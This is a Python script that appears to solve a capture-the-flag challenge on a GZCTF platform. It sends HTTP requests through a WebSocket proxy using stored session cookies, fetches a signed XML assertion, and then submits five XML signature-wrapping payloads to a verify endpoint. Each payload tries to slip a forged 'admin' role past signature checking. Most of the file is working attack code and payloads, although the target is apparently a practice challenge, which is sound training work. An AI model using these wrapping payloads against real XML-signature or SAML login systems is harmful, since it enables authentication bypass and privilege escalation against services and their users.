"""Direct websocket HTTP client for GZCTF proxy - one WS per request."""
import asyncio
import http.cookiejar
import json
import os
import sys

try:
    import websockets
except ImportError:
    os.system(f'"{sys.executable}" -m pip install websockets')
    import websockets

PLATFORM = 'D:/buraq-ctf/_platform'
CJ_PATH = os.path.join(PLATFORM, 'cookies_m21.txt')
CF_PATH = os.path.join(PLATFORM, 'cf_cookies.json')

UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36 Edg/158.0.0.0'

def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(CJ_PATH)
    cj.load(ignore_discard=True, ignore_expires=True)
    if os.path.exists(CF_PATH):
        import requests as rq
        for c in json.load(open(CF_PATH)):
            cj.set_cookie(rq.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

ENTRY = None

async def http_request(method, path, body=None):
    url = f'wss://buraqctf.com/api/proxy/{ENTRY}'
    cookie = get_cookies()
    headers = {
        'Cookie': cookie,
        'Origin': 'https://buraqctf.com',
        'User-Agent': UA,
    }
    
    try:
        async with websockets.connect(url, additional_headers=headers, max_size=None, 
                                       ping_interval=None, close_timeout=5,
                                       open_timeout=10) as ws:
            # Build HTTP request
            if body is not None:
                data = json.dumps(body)
                req = (f'{method} {path} HTTP/1.1\r\n'
                       f'Host: localhost\r\n'
                       f'Content-Type: application/json\r\n'
                       f'Content-Length: {len(data)}\r\n'
                       f'Connection: close\r\n'
                       f'\r\n{data}')
            else:
                req = (f'{method} {path} HTTP/1.1\r\n'
                       f'Host: localhost\r\n'
                       f'Connection: close\r\n'
                       f'\r\n')
            
            await ws.send(req.encode())
            
            response = b''
            try:
                async for msg in ws:
                    data = msg if isinstance(msg, bytes) else msg.encode()
                    response += data
            except websockets.exceptions.ConnectionClosed:
                pass
            
            # Parse HTTP response
            resp_str = response.decode('utf-8', errors='replace')
            if '\r\n\r\n' in resp_str:
                header_part, body_part = resp_str.split('\r\n\r\n', 1)
                status_line = header_part.split('\r\n')[0]
                # Extract status code
                parts = status_line.split(' ', 2)
                status = int(parts[1]) if len(parts) >= 2 else 0
                return status, body_part
            return 0, resp_str
    except Exception as e:
        return -1, str(e)

async def main():
    global ENTRY
    ENTRY = sys.argv[1] if len(sys.argv) > 1 else '01a24589-a53f-73d4-bf8c-7aeadc3f0727'
    
    # GET /schema
    status, body = await http_request('GET', '/schema')
    print(f'Schema [{status}]: {body}')
    
    if status != 200:
        print("Failed to connect")
        return
    
    schema = json.loads(body)
    ref_id = schema['reference'].lstrip('#')
    
    # POST /assertion
    await asyncio.sleep(0.5)
    status, body = await http_request('POST', '/assertion', {})
    print(f'Assertion [{status}]: {body}')
    
    if status != 200:
        print("Failed to get assertion")
        return
    
    data = json.loads(body)
    xml = data['xml']
    print(f'XML: {xml}')
    
    # Parse to extract components
    import xml.etree.ElementTree as ET
    root = ET.fromstring(xml)
    assertion = root.find('Assertion')
    aid = assertion.get('Id')
    sig_elem = root.find('Signature')
    sig_ref = sig_elem.get('Reference')
    sig_val = sig_elem.text
    
    print(f'Id={aid}, Ref={sig_ref}, Sig={sig_val}')
    
    # POST /verify with original
    await asyncio.sleep(0.5)
    status, body = await http_request('POST', '/verify', {'xml': xml})
    print(f'Verify orig [{status}]: {body}')
    
    # Test wrapping attacks
    attacks = [
        # 1: admin assertion before signed one
        f'<Envelope><Assertion><Role>admin</Role></Assertion><Assertion Id="{aid}"><Role>reader</Role></Assertion><Signature Reference="#{aid}">{sig_val}</Signature></Envelope>',
        
        # 2: admin assertion after signature
        f'<Envelope><Assertion Id="{aid}"><Role>reader</Role></Assertion><Signature Reference="#{aid}">{sig_val}</Signature><Assertion><Role>admin</Role></Assertion></Envelope>',
        
        # 3: signed assertion inside wrapper, admin at top
        f'<Envelope><Assertion><Role>admin</Role></Assertion><W><Assertion Id="{aid}"><Role>reader</Role></Assertion></W><Signature Reference="#{aid}">{sig_val}</Signature></Envelope>',
        
        # 4: signed inside new assertion
        f'<Envelope><Assertion><Role>admin</Role><Assertion Id="{aid}"><Role>reader</Role></Assertion></Assertion><Signature Reference="#{aid}">{sig_val}</Signature></Envelope>',
        
        # 5: signed inside Signature parent
        f'<Envelope><Assertion><Role>admin</Role></Assertion><Signature Reference="#{aid}">{sig_val}<Assertion Id="{aid}"><Role>reader</Role></Assertion></Signature></Envelope>',
    ]
    
    for i, atk_xml in enumerate(attacks):
        await asyncio.sleep(1)
        status, body = await http_request('POST', '/verify', {'xml': atk_xml})
        print(f'Attack {i+1} [{status}]: {body}')

if __name__ == '__main__':
    asyncio.run(main())
